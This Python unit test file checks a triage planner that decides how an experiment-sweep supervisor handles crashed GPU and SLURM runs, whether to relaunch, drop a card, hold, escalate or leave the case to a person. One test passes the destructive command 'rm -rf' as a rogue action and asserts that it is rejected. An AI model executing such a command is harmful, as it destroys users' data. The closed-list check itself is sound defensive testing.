"""rx.triage, local.apply and `rx.py edit`: v1's P cases ported by assertion, over outbox items.

Plan-level cases build the item the pass would park (poll -> park) and ask `triage.plan` directly;
the pass-level wiring — a reset relaunching in the pass that saw it, the hold cycle, the spawn
decision, the done kinds — is in test_supervisor. `free_vram_fraction` is patched: no case reads a
real card, and no case starts a supervisor.
"""

import contextlib
import io
import os
import re
import sys
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from rx import checkin_guard, cli, common, outbox, paths, triage  # noqa: E402
from rx.backends import local  # noqa: E402
from rx.tests import support  # noqa: E402

# slurm's Tier-1 table is prose and is read from here; local's moved into the code and is
# published by `rx.py triage-table`, so only its pointer sentence is read from this file.
CRASH_MD = {
    "local": os.path.join(local.CLAUDE_DIR, "skills", "run-experiments", "resources", "crash.md"),
    "slurm": os.path.join(local.CLAUDE_DIR, "skills", "slurm-experiments", "resources", "crash.md"),
}
# Courier Mode's paste line greps the dead_gpu shapes by hand; `.` stands for each `'` there (fish quoting).
COURIER_MD = os.path.join(local.CLAUDE_DIR, "skills", "slurm-experiments", "resources", "alternate-modes.md")

TRACEBACK = 'Traceback (most recent call last)\n  File "t.py"\nValueError: x'
OOM = "torch.cuda.OutOfMemoryError: CUDA out of memory"


def quiet(fn, *args, **kw):
    out = io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
        result = fn(*args, **kw)
    return result, out.getvalue()


def attempt(reason: str, gpu=0) -> dict:
    return {
        "pid": None,
        "gpu": gpu,
        "started": "2026-09-02T10:00:00+02:00",
        "ended": "2026-09-02T10:01:00+02:00",
        "status": "crashed",
        "error_type": reason,
    }


def act(action: str, **params) -> triage.Plan:
    return triage.Plan(decision="act", action=action, params=params)


class TriageCase(support.SweepCase):
    """Crashed entries as the tick leaves them, parked as the pass parks them."""

    def crashed(self, eid, tail, reason="exit", attempts=1, command="python train.py --lr 1e-3", gpu=0, log=None):
        log = log or os.path.join(self.tmp.name, f"{eid}.log")
        if tail is not None:
            with open(log, "w") as f:
                f.write(tail + "\n")
        return support.entry(
            eid,
            log,
            self.token(),
            command,
            status="crashed",
            error_type=reason,
            gpu=gpu,
            attempts=[attempt(reason, gpu) for _ in range(attempts)],
        )

    def parked(self, sweep_dir):
        """poll -> park every flag: (sw, {key: item})."""
        sw = local.load(sweep_dir)
        obs = local.poll(sw)
        return sw, {f.key: outbox.park(sw, f)[0] for f in obs.flags}

    def one(self, entries, name="sw", **top):
        d = self.sweep(entries, name=name, **top)
        sw, items = self.parked(d)
        (item,) = items.values()
        return d, sw, item

    def fixes(self, sweep_dir) -> list:
        path = os.path.join(sweep_dir, "fix_log.json")
        return support.read_json(path) if os.path.isfile(path) else []

    def manifest_bytes(self, sweep_dir) -> bytes:
        with open(os.path.join(sweep_dir, "manifest.json"), "rb") as f:
            return f.read()


class PlanTests(TriageCase):
    def test_p3_no_row_escalates_and_leaves_r4(self):
        d, sw, item = self.one([self.crashed("e1", "Segmentation fault (core dumped)")])
        plan = triage.plan(sw, item)
        self.assertEqual(
            ("act", "escalate", "R4", "R4", "free", None),
            (plan.decision, plan.action, plan.residue_after, plan.kind, plan.cost, plan.row),
        )
        self.assertEqual(("no Tier-1 row matched", triage.NOVEL_GUARD), (plan.why, plan.guard))
        self.assertEqual(("e1", "exit", d), (plan.params["experiment_id"], plan.params["error_type"], plan.params["logdir"]))
        ok, detail = local.apply(sw, plan)
        self.assertEqual((True, "e1 status=escalated"), (ok, detail))
        self.assertEqual("escalated", self.entries(d)["e1"]["status"])
        (fix,) = self.fixes(d)
        self.assertEqual(
            ("e1", 2, "exit", "tick", 1, "escalated by the supervisor: no Tier-1 row matched the log tail"),
            (fix["experiment_id"], fix["tier"], fix["error_type"], fix["by"], fix["attempt"], fix["fix"]),
        )

    def test_p23_unpatterned_traceback_is_r1(self):
        d, sw, item = self.one([self.crashed("e1", TRACEBACK)])
        self.assertIn("Traceback (most recent call last)", item["excerpt"], "the parked excerpt carries the traceback")
        plan = triage.plan(sw, item)
        self.assertEqual(("act", "escalate", "R1"), (plan.decision, plan.action, plan.residue_after))
        self.assertEqual(
            "root-cause this traceback yourself (at most one per run, no agent), write diagnosis_<id>.md, leave it escalated",
            plan.guard,
        )
        # the log gone: the parked excerpt still decides the kind (the tail falls back to it)
        os.remove(item["log"])
        self.assertEqual("R1", triage.plan(sw, item).residue_after)

    def test_p4_retries_spent_escalate(self):
        d, sw, item = self.one([self.crashed("e1", "CUDA error: unspecified launch failure", reason="cuda", attempts=3)])
        plan = triage.plan(sw, item)
        self.assertEqual(("act", "escalate", "R4"), (plan.decision, plan.action, plan.residue_after))
        self.assertEqual("3 recorded cuda attempts on this entry — the retries are spent", plan.why)
        self.assertEqual("escalated by the retry arithmetic — say what is left to try", plan.guard)

    def test_p4b_attempts_from_the_entry_never_the_fix_log(self):
        # three cuda fixes recorded but ONE attempt on the entry: the rail stays quiet (the cuda
        # recurrence rule — drop the card — is what a recorded fix triggers, never an escalation)
        d = self.sweep([self.crashed("e1", "CUDA error: x", reason="cuda", attempts=1)], gpus=[0, 1])
        support.write_json(
            os.path.join(d, "fix_log.json"),
            [{"experiment_id": "e1", "error_type": "cuda", "fix": "x", "tier": 1, "by": "tick"}] * 3,
        )
        sw, items = self.parked(d)
        plan = triage.plan(sw, items["crashed-e1-a1"])
        self.assertEqual(("act", "drop_gpu"), (plan.decision, plan.action))
        # three attempts on the entry and NO fix log at all: the rail fires
        d2 = self.sweep([self.crashed("e1", "CUDA error: x", reason="cuda", attempts=3)], name="spent")
        sw2, items2 = self.parked(d2)
        plan2 = triage.plan(sw2, items2["crashed-e1-a3"])
        self.assertEqual(("act", "escalate"), (plan2.decision, plan2.action))
        self.assertIn("the retries are spent", plan2.why)
        self.assertFalse(os.path.exists(os.path.join(d2, "fix_log.json")))
        # the SLURM shape of the same rule: no mirror manifest, the item's own attempt index is the count
        d3 = os.path.join(self.tmp.name, "mirror")
        os.makedirs(d3)
        sw3 = common.Sweep(dir=d3, backend="slurm", name="mirror", limits={"enabled": False})
        parked, _created = outbox.park(
            sw3, outbox.Flag("crashed", key="crashed-e1-a3", experiment_id="e1", reason="host_oom", attempt=3, excerpt="")
        )
        plan3 = triage.plan(sw3, parked)
        self.assertEqual(
            ("act", "slurm_escalate", "burst", "R4"), (plan3.decision, plan3.action, plan3.cost, plan3.residue_after)
        )
        self.assertIn("3 recorded host_oom attempts", plan3.why)

    def test_p5_guarded_row_is_residue_and_changes_nothing(self):
        d, sw, item = self.one([self.crashed("e1", "torch.cuda.OutOfMemoryError: CUDA out of memory", reason="oom")])
        before = self.manifest_bytes(d)
        plan = triage.plan(sw, item)
        self.assertEqual(("residue", "R2", "oom", None), (plan.decision, plan.kind, plan.row, plan.action))
        self.assertIn("batch-size", plan.guard)
        self.assertEqual(before, self.manifest_bytes(d))
        self.assertEqual([], self.fixes(d))

    def test_p5b_a_leftover_act_false_gates_nothing(self):
        """`checkin: {"act": false}` was an option in an earlier version. A manifest that still carries the key is
        triaged like any other: the scriptable row acts, and an unmatched traceback is escalated."""
        leftover = {"enabled": False, "act": False}
        d, sw, item = self.one([self.crashed("e1", "CUDA error: x", reason="cuda")], checkin=leftover)
        plan = triage.plan(sw, item)
        self.assertEqual(("act", "reset", "cuda"), (plan.decision, plan.action, plan.row))
        d2, sw2, item2 = self.one([self.crashed("e1", TRACEBACK)], name="traceback", checkin=leftover)
        plan = triage.plan(sw2, item2)
        self.assertEqual(("act", "escalate", "R1"), (plan.decision, plan.action, plan.residue_after))
        self.assertFalse(hasattr(triage, "may_act"))

    def test_cuda_first_relaunch_then_drop_gpu(self):
        d, sw, item = self.one([self.crashed("e1", "CUDA error: x", reason="cuda")], gpus=[0, 1])
        plan = triage.plan(sw, item)
        self.assertEqual(("act", "reset", None, "cuda"), (plan.decision, plan.action, plan.residue_after, plan.row))
        self.assertEqual("first transient CUDA error — relaunch unchanged", plan.why)
        self.assertEqual(
            {"logdir": d, "experiment_id": "e1", "error_type": "cuda", "fix": "transient CUDA error: relaunched unchanged"},
            plan.params,
        )
        self.assertEqual((True, "e1 status=pending"), local.apply(sw, plan))
        e = self.entries(d)["e1"]
        self.assertEqual(("pending", False), (e["status"], "error_type" in e))
        self.assertEqual(("tick", 1, "cuda"), tuple(self.fixes(d)[0][k] for k in ("by", "tier", "error_type")))
        # the next attempt crashes cuda again: the card leaves the pool
        local.edit_manifest(
            sw, lambda m: m["experiments"][0].update(status="crashed", error_type="cuda", attempts=[attempt("cuda")] * 2)
        )
        sw, items = self.parked(d)
        plan = triage.plan(sw, items["crashed-e1-a2"])
        self.assertEqual(("act", "drop_gpu", 0), (plan.decision, plan.action, plan.params["gpu"]))
        self.assertEqual("cuda error recurred on this entry — dropping its GPU from the pool", plan.why)
        self.assertEqual((True, "e1 status=pending gpus=[1]"), local.apply(sw, plan))
        self.assertEqual([1], self.manifest_of(d)["gpus"])
        self.assertEqual("pending", self.entries(d)["e1"]["status"])
        # the last card is never dropped: refused, nothing written
        d3 = self.sweep([self.crashed("e1", "CUDA error: x", reason="cuda")], name="lastcard")
        support.write_json(
            os.path.join(d3, "fix_log.json"), [{"experiment_id": "e1", "error_type": "cuda", "fix": "x", "tier": 1}]
        )
        sw3, items3 = self.parked(d3)
        before = self.manifest_bytes(d3)
        ok, detail = local.apply(sw3, triage.plan(sw3, items3["crashed-e1-a1"]))
        self.assertEqual((False, "dropping GPU 0 would empty the pool — nothing changed"), (ok, detail))
        self.assertEqual(before, self.manifest_bytes(d3))
        self.assertEqual(1, len(self.fixes(d3)))

    def test_p14_hold_plans(self):
        d, sw, item = self.one([self.crashed("e1", "", reason="killed")])
        with mock.patch.object(triage, "free_vram_fraction", return_value=0.02):
            plan = triage.plan(sw, item, now=1000.0)
        self.assertEqual(("hold", "killed", 1000.0, None), (plan.decision, plan.row, plan.params["since"], plan.action))
        self.assertEqual("GPU 0 is saturated (2% free)", plan.why)
        with mock.patch.object(triage, "free_vram_fraction", return_value=None):  # P14e: unreadable card
            plan = triage.plan(sw, item, now=1000.0)
        self.assertEqual("hold", plan.decision)
        self.assertEqual("nothing here can read GPU 0 (nvidia-smi missing or failing)", plan.why)
        with mock.patch.object(triage, "free_vram_fraction", return_value=0.7):  # headroom: the reset
            plan = triage.plan(sw, item)
        self.assertEqual(("act", "reset", "killed"), (plan.decision, plan.action, plan.params["error_type"]))
        self.assertEqual("killed by an external signal, and the card has headroom", plan.why)
        # a hold's `since` is the item's own: a later saturated plan dates from the first hold
        held = outbox.mark(sw, item, triage={"row": "killed", "verdict": "hold", "since": 900.0, "why": "x"})
        with mock.patch.object(triage, "free_vram_fraction", return_value=0.02):
            plan = triage.plan(sw, held, now=1000.0)
        self.assertEqual(("hold", 900.0), (plan.decision, plan.params["since"]))
        # P14d: past HOLD_MAX_SECS the hold is residue, with the guard text
        old = outbox.mark(
            sw, item, triage={"row": "killed", "verdict": "hold", "since": 1000.0 - common.HOLD_MAX_SECS - 60, "why": "x"}
        )
        with mock.patch.object(triage, "free_vram_fraction", return_value=0.02):
            plan = triage.plan(sw, old, now=1000.0)
        self.assertEqual(("residue", "R2", "killed"), (plan.decision, plan.kind, plan.row))
        self.assertEqual(
            "held 3.0h: the card is still saturated (GPU 0 is saturated (2% free)) — relaunch it elsewhere, free the card, or escalate",
            plan.guard,
        )
        # a hold that was previously RESIDUE (not a hold) dates from now again
        self.assertEqual("crashed", self.entries(d)["e1"]["status"])
        self.assertEqual([], self.fixes(d), "a hold writes no fix_log line — waiting is not a fix")

    def test_requested_memory_wait_plans(self):
        """A crash item carrying a memory wait (`rx.py edit wait-memory`) plans as the `killed` row's gate at the
        larger of 20 % and the request's `free`. The retry rail still counts the entry's attempts[], and a kind
        the pass gives the item back ends the wait."""
        wait = {"free": 0.5, "by": "checkin", "fix": "transient co-tenant OOM", "at": 900.0}
        d, sw, item = self.one([self.crashed("e1", OOM, reason="oom")])
        self.assertIn("batch-size", triage.plan(sw, item).guard, "no wait asked for: the oom row's R2")
        held = outbox.mark(sw, item, wait_memory=wait, triage={"row": "oom", "verdict": "hold", "since": 900.0, "why": "x"})
        with mock.patch.object(triage, "free_vram_fraction", return_value=0.4):
            plan = triage.plan(sw, held, now=1000.0)
        self.assertEqual(("hold", 900.0, "oom"), (plan.decision, plan.params["since"], plan.row))
        self.assertEqual("GPU 0 has 40% free; the requested memory wait resets at 50%", plan.why)
        with mock.patch.object(triage, "free_vram_fraction", return_value=0.5):
            plan = triage.plan(sw, held, now=1000.0)
        self.assertEqual(("act", "reset", "oom", None), (plan.decision, plan.action, plan.params["error_type"], plan.kind))
        self.assertEqual(
            "memory-gated reset to pending (GPU 0: 50% free, the wait asked for 50%); requested by checkin: transient co-tenant OOM",
            plan.params["fix"],
        )
        again = triage.plan(sw, outbox.mark(sw, held, kind="R2"))
        self.assertEqual(("residue", "R2", "oom"), (again.decision, again.kind, again.row), "a kind again ends the wait")
        # three OOM attempts on the entry: the pass does not reset past the rail, it escalates
        d2, sw2, item2 = self.one([self.crashed("e1", OOM, reason="oom", attempts=3)], name="spent")
        with mock.patch.object(triage, "free_vram_fraction", return_value=0.9):
            plan = triage.plan(sw2, outbox.mark(sw2, item2, wait_memory=wait))
        self.assertEqual(("act", "escalate"), (plan.decision, plan.action))
        self.assertIn("3 recorded oom attempts on this entry", plan.why)

    def test_log_unreadable_relaunch_once_then_escalate(self):
        d, sw, item = self.one([self.crashed("e1", None, reason="log_unreadable")])
        self.assertEqual("", item["excerpt"])
        plan = triage.plan(sw, item)
        self.assertEqual(
            ("act", "reset", "log_unreadable", None),
            (plan.decision, plan.action, plan.params["error_type"], plan.residue_after),
        )
        self.assertEqual("the log was lost; relaunch regenerates it", plan.why)
        support.write_json(
            os.path.join(d, "fix_log.json"),
            [{"experiment_id": "e1", "error_type": "log_unreadable", "fix": "relaunched once", "tier": 1, "by": "tick"}],
        )
        plan = triage.plan(sw, item)
        self.assertEqual(("act", "escalate", None), (plan.decision, plan.action, plan.residue_after))
        self.assertIn("no readable log after a relaunch", plan.why)
        self.assertEqual("escalated by the supervisor: no readable log after one relaunch", plan.params["fix"])

    def test_stall_row_escalates_without_residue(self):
        d, sw, item = self.one([self.crashed("e1", "step 100\nstep 100", reason="stall")])
        plan = triage.plan(sw, item)
        self.assertEqual(("act", "escalate", None, "stall"), (plan.decision, plan.action, plan.residue_after, plan.row))
        self.assertEqual("a second confirmed hang — the kill is a user-session action, escalation is the rest", plan.why)

    def test_tyro_bool(self):
        self.assertEqual("python train.py --no-amp --seed 1", triage.tyro_bool_fix("python train.py --amp false --seed 1"))
        self.assertEqual("python train.py --amp", triage.tyro_bool_fix("python train.py --amp True"))
        self.assertIsNone(triage.tyro_bool_fix("python train.py --no-amp"))
        d, sw, item = self.one(
            [self.crashed("e1", "Unrecognized options: false", reason="tyro", command="python train.py --amp false")]
        )
        plan = triage.plan(sw, item)
        self.assertEqual(
            ("act", "tyro_bool", "python train.py --no-amp", "tyro"),
            (plan.decision, plan.action, plan.params["command"], plan.row),
        )
        self.assertEqual((True, "e1 status=pending command='python train.py --no-amp'"), local.apply(sw, plan))
        e = self.entries(d)["e1"]
        self.assertEqual(("pending", "python train.py --no-amp"), (e["status"], e["command"]))
        self.assertEqual(
            ("tyro", "tyro boolean form corrected to --flag/--no-flag"),
            (self.fixes(d)[0]["error_type"], self.fixes(d)[0]["fix"]),
        )
        # no boolean pair: the row's guard is the residue (R2)
        d2, sw2, item2 = self.one(
            [self.crashed("e1", "Unrecognized options: --lr", reason="tyro", command="python train.py --lr 1e-3")],
            name="tyro2",
        )
        plan = triage.plan(sw2, item2)
        self.assertEqual(("residue", "R2", "tyro"), (plan.decision, plan.kind, plan.row))
        self.assertEqual("which spelling does the entry point's own parser accept? never guess one", plan.guard)
        # a deterministic class recurring after a recorded fix escalates on sight
        support.write_json(
            os.path.join(d2, "fix_log.json"),
            [{"experiment_id": "e1", "error_type": "tyro", "fix": "x", "tier": 1, "by": "user"}],
        )
        plan = triage.plan(sw2, item2)
        self.assertEqual(("act", "escalate"), (plan.decision, plan.action))
        self.assertEqual("tyro is deterministic and recurred after a recorded fix", plan.why)

    def test_category_residues(self):
        sw = local.load(self.sweep([support.entry("e1", "x.log", "t", "true", status="completed")]))

        def park(category, key, **kw):
            return outbox.park(sw, outbox.Flag(category, key=key, **kw))[0]

        stalled = park(
            "stalled",
            "stalled-e1-a1",
            experiment_id="e1",
            attempt=1,
            log="",
            severity="warning",
            extra={"idle": 5, "util": "0", "step": "3"},
        )
        plan = triage.plan(sw, stalled)
        self.assertEqual(("residue", "R2", None), (plan.decision, plan.kind, plan.action))
        self.assertTrue(plan.guard.startswith("STALLED: util>0 or a step advanced = still working"))
        storm = park(
            "launch_hold", "launch_hold-launch_storm", reason="launch_storm", excerpt="3 consecutive instant launch failures"
        )
        plan = triage.plan(sw, storm)
        self.assertEqual(("residue", "R2"), (plan.decision, plan.kind))
        self.assertEqual(
            "the storm's entries share ONE cause — read the FIRST failed log, fix once, reset together", plan.guard
        )
        contra = park(
            "contradictory",
            "contradictory-e1",
            experiment_id="e1",
            log="",
            excerpt="PROC=gone GPU=unknown",
            severity="warning",
        )
        now = time.time()
        plan = triage.plan(sw, contra, now=now)
        # inside one idle floor (support's 3 s) the disagreement is a moment: a hold dated from the item's birth
        self.assertEqual(("hold", None, None), (plan.decision, plan.kind, plan.action))
        self.assertEqual(contra["created_at"], plan.params["since"])
        self.assertIn(f"idle floor {support.IDLE_S}s", plan.why)
        plan = triage.plan(sw, contra, now=now + support.IDLE_S)
        self.assertEqual(("residue", "R2"), (plan.decision, plan.kind))
        self.assertTrue(plan.guard.startswith("CONTRADICTORY: check.sh could not reconcile the signals"))
        with mock.patch.dict(os.environ, {"RX_IDLE_THRESHOLD_S": "0"}):
            self.assertEqual("residue", triage.plan(sw, contra, now=now).decision, "a floor of 0 is the GPU-box path")
        novel = park("quota", "quota", reason="quota", excerpt="over quota")
        plan = triage.plan(sw, novel)
        self.assertEqual(("residue", "R4", triage.NOVEL_GUARD), (plan.decision, plan.kind, plan.guard))
        # The lost-note item is a describe-only row of its own, not the novel guard: the work already
        # landed, so the run says what happened and never re-applies anything.
        lost = park("checkin_lost", "checkin_lost-20260904T101010-7", reason="timeout", excerpt="closed: crashed-e1-a1")
        plan = triage.plan(sw, lost)
        self.assertEqual(("residue", "R4"), (plan.decision, plan.kind))
        self.assertTrue(plan.guard.startswith("CHECK-IN LOST:"), plan.guard)
        self.assertIn("never re-apply or re-diagnose", plan.guard)

    def test_slurm_category_residues(self):
        """The SLURM rows: a SLURM sweep's own categories carry their own instructions — `contradictory` is sacct lag
        (not check.sh), `quota`/`submit_cap` are R2, `tick_notes` is a warning with kind None (never handed);
        a local sweep keeps the shared table (its `quota` stays novel, asserted in test_category_residues)."""
        d = os.path.join(self.tmp.name, "mirror")
        os.makedirs(d)
        sw = common.Sweep(dir=d, backend="slurm", name="mirror", limits={"enabled": False})

        def park(category, key, **kw):
            return outbox.park(sw, outbox.Flag(category, key=key, **kw))[0]

        plan = triage.plan(
            sw,
            park("contradictory", "contradictory-e1", experiment_id="e1", excerpt="STATE=COMPLETED SQ=PENDING SA=COMPLETED"),
        )
        self.assertEqual(("residue", "R2"), (plan.decision, plan.kind))
        self.assertTrue(plan.guard.startswith("CONTRADICTORY: sacct terminal but squeue still shows the job"), plan.guard)
        self.assertNotIn("check.sh", plan.guard)
        plan = triage.plan(sw, park("quota", "quota-b2", excerpt="over=8.0>rem=3.0: over budget", extra={"batch": "2"}))
        self.assertEqual(("residue", "R2"), (plan.decision, plan.kind))
        self.assertTrue(plan.guard.startswith("QUOTA:"))
        # The shrink option is a command the session actually has. `manifest_helper.py` runs ON THE
        # CLUSTER (pushed bundle) and is not on the session's PATH; `rx.py edit fail` is the local verb
        # that reaches it over one burst, and it is what the prose tells the reader to run.
        self.assertIn('`rx.py edit fail --sweep-dir <mirror> --id <E> --fix "quota"`', plan.guard)
        self.assertNotIn("manifest_helper.py `fail`", plan.guard)
        plan = triage.plan(
            sw, park("submit_cap", "submit_cap", reason="submit_limit", excerpt="reason=submit_limit batch=1 cap=8 live=8")
        )
        self.assertEqual(("residue", "R2"), (plan.decision, plan.kind))
        self.assertTrue(plan.guard.startswith("SUBMIT CAP:"))
        plan = triage.plan(sw, park("tick_notes", "tick_notes", reason="inspect_timeout", excerpt="x", severity="warning"))
        self.assertEqual(("residue", None), (plan.decision, plan.kind), "a warning: mechanical, never handed")
        self.assertTrue(plan.guard.startswith("TICK NOTES (warning, never handed)"))
        plan = triage.plan(sw, park("novel_thing", "novel_thing", excerpt="?"))
        self.assertEqual(("residue", "R4", triage.NOVEL_GUARD), (plan.decision, plan.kind, plan.guard))
        self.assertEqual(
            {"contradictory", "quota", "submit_cap", "tick_notes", "tick_error", "code_drift"},
            set(triage.CATEGORY_RESIDUE_SLURM),
        )

    def test_a_refined_traceback_reason_is_r1_on_slurm(self):
        """The mirror refines a `failed` whose stderr tail is only a traceback into `traceback`, a reason
        NO TRIAGE_SLURM row claims — so the planner escalates the entry and leaves R1 (root-cause first)
        instead of the generic `failed` guard. The refinement is the backend's; this is the planner's half."""
        d = os.path.join(self.tmp.name, "mirror-tb")
        os.makedirs(d)
        sw = common.Sweep(dir=d, backend="slurm", name="mirror-tb", limits={"enabled": False})
        self.assertIsNone(triage.classify("slurm", "traceback", ""), "no row claims the refined reason")

        def parked(reason):
            item, _created = outbox.park(
                sw,
                outbox.Flag(
                    "crashed",
                    key=f"crashed-e{reason}-a1",
                    experiment_id=f"e{reason}",
                    reason=reason,
                    attempt=1,
                    log="/remote/e.out",
                    excerpt='Traceback (most recent call last)\n  File "train.py", line 9\nValueError: bad shape',
                ),
            )
            return item

        plan = triage.plan(sw, parked("traceback"))
        self.assertEqual(("act", "slurm_escalate", "R1"), (plan.decision, plan.action, plan.residue_after))
        self.assertEqual(
            "root-cause this traceback yourself (at most one per run, no agent), write diagnosis_<id>.md, leave it escalated",
            plan.guard,
        )
        self.assertEqual("traceback", plan.params["error_type"], "the fix log records what the tail actually said")
        # the same tail under the tick's unrefined word is the generic row: R2, no escalation
        plan = triage.plan(sw, parked("failed"))
        self.assertEqual(("residue", "R2", "failed"), (plan.decision, plan.kind, plan.row))

    def test_dead_gpu_is_r2_never_escalated(self):
        """A reason the mirror refined to `dead_gpu` is crash.md's *Dead GPU node* question, R2 — not R1, and no act:
        an exclude is right for one dead card and wrong for a broken venv that fails every node alike. Its pattern
        rows sit ahead of the traceback's and the OOMs', and its retries are counted like any class's."""
        d = os.path.join(self.tmp.name, "mirror-gpu")
        os.makedirs(d)
        sw = common.Sweep(dir=d, backend="slurm", name="mirror-gpu", limits={"enabled": False})
        tail = "Traceback (most recent call last)\nRuntimeError: Unable to initialize backend 'cuda': x\nRESOURCE_EXHAUSTED"
        self.assertEqual("dead_gpu", triage.classify("slurm", "", tail)["reason"], "first in the pattern loop")

        def parked(attempt):
            flag = outbox.Flag(
                "crashed", key=f"crashed-e1-a{attempt}", experiment_id="e1", reason="dead_gpu", attempt=attempt, excerpt=tail
            )
            return outbox.park(sw, flag)[0]

        plan = triage.plan(sw, parked(1))
        self.assertEqual(("residue", "R2", "dead_gpu", None), (plan.decision, plan.kind, plan.row, plan.action))
        self.assertIn("keep coming from one NodeList while tasks elsewhere complete", plan.guard)
        self.assertIn("mid-sync venv/CUDA install, not the node: escalate", plan.guard)
        # no fetched manifest: the parked attempt index stands in for attempts[] — the third in a row escalates
        plan = triage.plan(sw, parked(3))
        self.assertEqual(("act", "slurm_escalate", "R4"), (plan.decision, plan.action, plan.residue_after))
        self.assertEqual("3 recorded dead_gpu attempts on this entry — the retries are spent", plan.why)
        # a fetched attempts[] decides instead: attempts of another class never count toward dead_gpu's three
        support.write_json(
            os.path.join(d, "remote_manifest.json"),
            {"experiments": [{"id": "e1", "attempts": [{"error_type": "timeout"}] * 2 + [{"error_type": "dead_gpu"}]}]},
        )
        plan = triage.plan(sw, parked(3))
        self.assertEqual(("residue", "R2"), (plan.decision, plan.kind))

    def test_p12b_closed_list(self):
        d, sw, item = self.one([self.crashed("e1", "CUDA error: x", reason="cuda")])
        before = self.manifest_bytes(d)
        for rogue in ("rm -rf", None, "cuda_reset", "slurm_escalate", "hold"):
            ok, detail = local.apply(sw, act(rogue, experiment_id="e1"))
            self.assertFalse(ok, rogue)
            self.assertIn("unknown action", detail)
            for action in local.ACTIONS:
                self.assertIn(action, detail)
        self.assertEqual(before, self.manifest_bytes(d))
        self.assertEqual([], self.fixes(d))

    def test_apply_preconditions_and_landed(self):
        d = self.sweep(
            [
                self.crashed("e1", "CUDA error: x", reason="cuda"),
                support.entry("e2", "b.log", self.token(), "true", status="running"),
                support.entry("e3", "c.log", self.token(), "true", status="escalated"),
            ],
            gpus=[0, 1],
        )
        sw = local.load(d)
        self.assertEqual(
            (False, "entry is escalated, not crashed — another responder took it"),
            local.apply(sw, act("reset", experiment_id="e3")),
            "the supervisor's plan came from a flag; a moved entry is another responder's",
        )
        self.assertEqual((True, "e3 status=pending"), local.apply(sw, act("reset", experiment_id="e3"), by="user"))
        self.assertEqual(
            (False, "entry is running — a reset would relaunch on top of the live worker; stop it first"),
            local.apply(sw, act("reset", experiment_id="e2"), by="user"),
        )
        self.assertEqual((False, "no such entry 'nope'"), local.apply(sw, act("reset", experiment_id="nope"), by="user"))
        self.assertEqual(
            (False, "set_command needs a command"), local.apply(sw, act("set_command", experiment_id="e1"), by="user")
        )
        self.assertEqual((True, "e1 status=escalated"), local.apply(sw, act("escalate", experiment_id="e1"), by="user"))
        self.assertEqual((True, "already escalated"), local.apply(sw, act("escalate", experiment_id="e1"), by="user"))
        self.assertEqual(2, len(self.fixes(d)), "a landed edit writes no second fix_log line")
        self.assertEqual(
            (True, "e1 status=failed"), local.apply(sw, act("fail", experiment_id="e1", fix="hopeless"), by="user")
        )
        self.assertEqual(
            ("user", 2, "cuda", "hopeless"), tuple(self.fixes(d)[-1][k] for k in ("by", "tier", "error_type", "fix"))
        )
        self.assertEqual((True, "already without a launch_hold"), local.apply(sw, act("clear_hold"), by="user"))
        local.edit_manifest(sw, lambda m: m.__setitem__("launch_hold", {"reason": "launch_storm"}))
        self.assertEqual((True, "launch_hold cleared"), local.apply(sw, act("clear_hold"), by="user"))
        self.assertNotIn("launch_hold", self.manifest_of(d))
        self.assertEqual(3, len(self.fixes(d)), "clear_hold is a sweep-level latch, not an entry's fix")
        self.assertEqual(
            (True, "e3 status=pending command='python x.py'"),
            local.apply(sw, act("reset", experiment_id="e3", command="python x.py"), by="user"),
        )
        self.assertEqual("python x.py", self.entries(d)["e3"]["command"])

    def test_p18_bump_mem_and_exclude_node(self):
        self.assertEqual("#SBATCH --mem=96G --time=1:00:00\n", triage.bump_mem("#SBATCH --mem=64G --time=1:00:00\n"))
        self.assertIsNone(triage.bump_mem("#SBATCH --mem=0\n"), "--mem=0 is all the node's memory: nothing to bump")
        self.assertIsNone(triage.bump_mem("#SBATCH --mem-per-cpu=4G\n"))
        self.assertEqual("#SBATCH --mem=48\n", triage.bump_mem("#SBATCH --mem=32\n"), "no unit stays no unit: megabytes")
        self.assertEqual("#SBATCH --mem=96000\n", triage.bump_mem("#SBATCH --mem=64000\n"))
        self.assertEqual("#SBATCH --mem=96g\n", triage.bump_mem("#SBATCH --mem=64g\n"), "a lowercase unit is kept")
        self.assertEqual("#SBATCH --mem=5M\n", triage.bump_mem("#SBATCH --mem=3M\n"))
        self.assertEqual(
            "#!/bin/bash\n\n# a comment\n#SBATCH --mem=6G\nsrun train\n#SBATCH --mem=4G\n",
            triage.bump_mem("#!/bin/bash\n\n# a comment\n#SBATCH --mem=4G\nsrun train\n#SBATCH --mem=4G\n"),
            "only the header: sbatch reads no directive after the first command",
        )
        self.assertIsNone(triage.bump_mem("#!/bin/bash\nsrun train\n#SBATCH --mem=4G\n"))
        body = "#!/bin/bash\n#SBATCH --time=1:00:00\n#SBATCH --mem=64G\nsrun train\n"
        self.assertEqual(
            "#!/bin/bash\n#SBATCH --time=1:00:00\n#SBATCH --mem=64G\n#SBATCH --exclude=n1\nsrun train\n",
            triage.exclude_node(body, "n1"),
        )
        merged = triage.exclude_node(body.replace("--mem=64G", "--mem=64G\n#SBATCH --exclude=n0"), "n1")
        self.assertIn("#SBATCH --exclude=n0,n1\n", merged)
        self.assertIsNone(triage.exclude_node(merged, "n1"), "already excluded: not the fix")
        self.assertIsNone(triage.exclude_node(body, ""))
        self.assertIsNone(triage.exclude_node("srun train\n", "n1"), "no directive line to append after")

    def test_slurm_rows_plan_shape(self):
        d = os.path.join(self.tmp.name, "mirror")
        os.makedirs(d)
        sw = common.Sweep(dir=d, backend="slurm", name="mirror", limits={"enabled": False})

        def parked(reason, key, **kw):
            return outbox.park(
                sw, outbox.Flag("crashed", key=key, experiment_id="e1", reason=reason, attempt=1, excerpt="", **kw)
            )[0]

        # without the SLURM backend on disk a staging row is residue and a queue read is transport
        plan = triage.plan(sw, parked("host_oom", "crashed-e1-a1"))
        self.assertEqual(("residue", "R2", "host_oom"), (plan.decision, plan.kind, plan.row))
        self.assertIn("cannot stage the fix", plan.guard)
        plan = triage.plan(sw, parked("submit_timeout", "crashed-e2-a1"))
        self.assertEqual(("transport", "submit_timeout"), (plan.decision, plan.row))
        plan = triage.plan(sw, parked("preempted", "crashed-e3-a1"))
        self.assertEqual(("residue", "R4", "preempted"), (plan.decision, plan.kind, plan.row))
        self.assertIn("preemption budget spent", plan.guard)
        plan = triage.plan(sw, parked("timeout", "crashed-e4-a1"))
        self.assertEqual(("residue", "R2"), (plan.decision, plan.kind))
